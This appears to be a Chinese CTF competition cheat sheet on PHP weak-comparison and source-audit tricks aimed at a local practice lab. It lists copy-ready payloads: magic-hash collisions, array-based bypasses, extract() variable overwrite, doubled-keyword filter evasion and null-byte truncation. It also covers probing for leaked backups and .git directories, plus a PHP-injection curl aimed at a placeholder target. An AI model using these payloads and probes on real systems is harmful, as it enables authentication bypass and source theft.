# PHP 弱类型 & 源码审计 · 比赛实战卡（精简版）

> 看到 PHP 源码就不要慌，先翻第 1 节速查表，找到形状一致的就抄 payload。

---

## 1. 速查表（只看这张也行）

### 1.1 弱比较

| 源码长这样 | payload |
|---|---|
| `md5($a) == md5($b) && $a != $b` | `?a=QNKCDZO&b=240610708` |
| `md5($a) === md5($b)` | `?a[]=1&b[]=2`（数组两边都变 null） |
| `sha1($a) == sha1($b)` | `?a=aaroZmOk&b=aaK1STfY` |
| `$x == 0` | `?x=abc` 或 `?x=0e1` |
| `$x == $y`（两个输入） | `?x=1e2&y=100` |
| `strcmp($a,$b) == 0` | `?a[]=1&b=2` |
| `strlen($x) == 0` | `?x[]=1` |
| `in_array($x, ['1','2'])` | `?x=1abc`（PHP7） |

### 1.2 变量覆盖

| 源码 | payload |
|---|---|
| `extract($_GET)` | `?目标变量名=想要的值` |
| `parse_str($s)` 单参数 | `?s=target=value` |
| `foreach($_GET as $k=>$v) $$k=$v` | `?目标变量名=想要的值` |

### 1.3 过滤绕过

| 过滤器 | 绕过 |
|---|---|
| `str_replace('flag','',...)` | `flflagag` |
| `str_replace('select','',...)` | `selselectect` |
| `str_ireplace`（不分大小写） | `flFlagAG` 双写 + 混大小写 |
| `preg_match('/flag/i',$x)` | 传数组 `?x[]=flag` |
| 长度限制 `strlen($x) < 10` | `?x[]=...`（返回 null） |
| 后缀检查 `substr($f,-4)=='.php'` | `?f=x.php%00.png`（PHP<5.3.4） |

### 1.4 固定答案（背下来）

```
md5 0e：  QNKCDZO   240610708   aabg7XSs   aabC9RqS   0e215962017
sha1 0e： aaroZmOk  aaK1STfY
```

**`===` 破不了怎么办** → 传数组 `?a[]=1&b[]=2`，两边都变 `null`，`null === null` 成立 ✅

---

## 2. 核心原理（30 秒版）

**PHP 7 的 `==` 会把字符串转数字再比**：

```
"abc"    → 0     （开头没数字）
"1abc"   → 1
"abc1"   → 0
"1e2"    → 100
"0e123"  → 0     （科学计数法）
"0"      → 0
```

所以：

```php
"abc"   == 0        // true ！
"0e123" == "0e456"  // true ！（都是 0）
"1e2"   == "100"    // true
""      == null     // true
[]      == false    // true
```

**`===` 才安全** → 但可以用数组破。

---

## 3. 五招详解

### 第 1 招：MD5 0e 碰撞

```php
if (md5($_GET['a']) == md5($_GET['b']) && $_GET['a'] !== $_GET['b']) { echo $flag; }
```

```
?a=QNKCDZO&b=240610708
```

**为什么**：两个 md5 都是 `0e830400...` 这种形式 → `==` 当科学计数法 0 → 相等。

### 第 2 招：`== 0`

```php
if (isset($_GET['p']) && $_GET['p'] == 0) { echo $flag; }
```

```
?p=abc
?p=0e1        （如果同时有 p !== '0'）
```

### 第 3 招：strcmp 数组

```php
if (strcmp($_GET['a'], $_GET['b']) == 0 && $_GET['a'] !== $_GET['b']) { echo $flag; }
```

```
?a[]=1&b=2
```

**为什么**：`strcmp(数组, 字符串)` → 报错返回 `null` → `null == 0` → true。

### 第 4 招：变量覆盖

```php
$is_admin = 'false';
extract($_GET);
if ($is_admin === 'true') { echo $flag; }
```

```
?is_admin=true
```

### 第 5 招：双写绕过

```php
$q = str_replace('flag', '', $_GET['q']);
if ($q === 'flag') { echo $flag; }
```

```
?q=flflagag
```

**推导**：`flflagag` → 删掉中间的 `flag` → 剩 `fl` + `ag` = `flag` ✅

**通用公式**：想要 `X`，过滤器删 `X` → 输入 `X` 的前半 + `X` + `X` 的后半。

| 想得到 | 输入 |
|---|---|
| `flag` | `flflagag` |
| `select` | `selselectect` |
| `union` | `uniunionon` |

---

## 4. 函数传数组（最万能的一招）

| 函数 | 传数组的结果 | 能破什么 |
|---|---|---|
| `strcmp` / `strcasecmp` | `null` | `== 0` ✅ |
| `strlen` | `null` | `== 0` ✅ |
| `md5` / `sha1` | `null` | **`===`** ✅ |
| `preg_match` | `false` | `!preg_match` ✅ |
| `strpos` | `null` | `!== false` 判断失效 |
| `in_array` | 看情况 | 松散模式可绕 |

**写法**：URL 里 `?a[]=1` 就是数组。

---

## 5. 源码审计：三类高频坑

### 5.1 判断顺序颠倒

```php
$q = $_GET['q'];
if ($q === 'flag') { echo $flag; }   // 先判断
$q = str_replace('flag', '', $q);     // 后过滤（没用）
```

→ 直接传 `?q=flag`。

### 5.2 危险函数清单（看到就想办法喂输入）

| 函数 | 危险点 |
|---|---|
| `eval()` / `assert()` | 执行 PHP 代码 |
| `system` / `exec` / `shell_exec` / `passthru` / 反引号 | 执行系统命令 |
| `include` / `require` | 文件包含 |
| `unserialize()` | 反序列化 |
| `preg_replace` + `/e` | 执行（PHP<7） |
| `create_function()` | 等于 eval（PHP<8） |
| `call_user_func()` / `array_map()` | 调任意函数 |
| `extract()` / `parse_str()` / `$$` | 变量覆盖 |
| `file_put_contents()` | 写文件 |

### 5.3 看到源码题怎么做

```
1. 找 $_GET / $_POST / $_COOKIE 出现在哪
2. 看它参与什么比较
3. 对照第 1 节速查表
4. 套 payload
```

---

## 6. 判断流程（卡住看这里）

```
不能读源码？
  ├─ 试 ?source=1 / ?src=1
  ├─ 试 index.php~ / index.php.bak / index.php.swp
  ├─ 试 /www.zip / /backup.zip / /src.zip
  ├─ 试 /.git/ → git-dumper
  └─ 都没有 → 8 分钟到，换题
```

---

## 7. PHP 版本差异（重要）

| 行为 | PHP 5/7 | PHP 8 |
|---|---|---|
| `"abc" == 0` | **true** | **false** |
| `md5([]) == md5([])` | true(null) | **抛 TypeError** |
| `strcmp([], "x")` | null | **抛 TypeError** |
| `in_array("1abc",["1"])` | true | **false** |
| `assert("代码")` | 执行 | 不执行 |
| `preg_replace /e` | 支持 | 移除 |

**判断版本**：

```bash
# 报错页面里常有；或
curl -s "http://TARGET/?x=<?php phpinfo();?>"
# 行为测试：传数组报 warning = PHP7，报 TypeError = PHP8
```

**先当 PHP 7 打**，全都不通再考虑 8。

---

## 8. 靶场坐标

| 关 | 地址 | payload |
|---|---|---|
| L1 MD5 | `localhost:8888/wt/l1.php` | `?a=QNKCDZO&b=240610708` |
| L2 `==0` | `/wt/l2.php` | `?p=abc` |
| L3 strcmp | `/wt/l3.php` | `?a[]=1&b=2` |
| L4 变量覆盖 | `/wt/l4.php` | `?is_admin=true` |
| L5 双写 | `/wt/l5.php` | `?q=flflagag` |

flag：`/flag_weak.txt` = `flag{weak_type_2026}`

---

## 9. 口诀

```
看到 ==   → 0e / abc / 数组
看到 ===  → 数组（两边都 null）
看到 md5  → QNKCDZO 240610708
看到 strcmp → a[]=1
看到 extract → 直接覆盖
看到 str_replace → 双写
看到 preg_match → 传数组
看到 eval/system → 直接写代码
都不通 → 8 分钟到，换题
```

---

## 10. 复制区

```
# 弱比较
?a=QNKCDZO&b=240610708
?p=abc
?p=0e1
?x=1e2&y=100

# 数组破一切
?a[]=1&b[]=2
?x[]=abc

# 变量覆盖
?is_admin=true
?s=is_admin=true

# 双写
?q=flflagag
?q=selselectect

# 大小写
?q=Flag
```
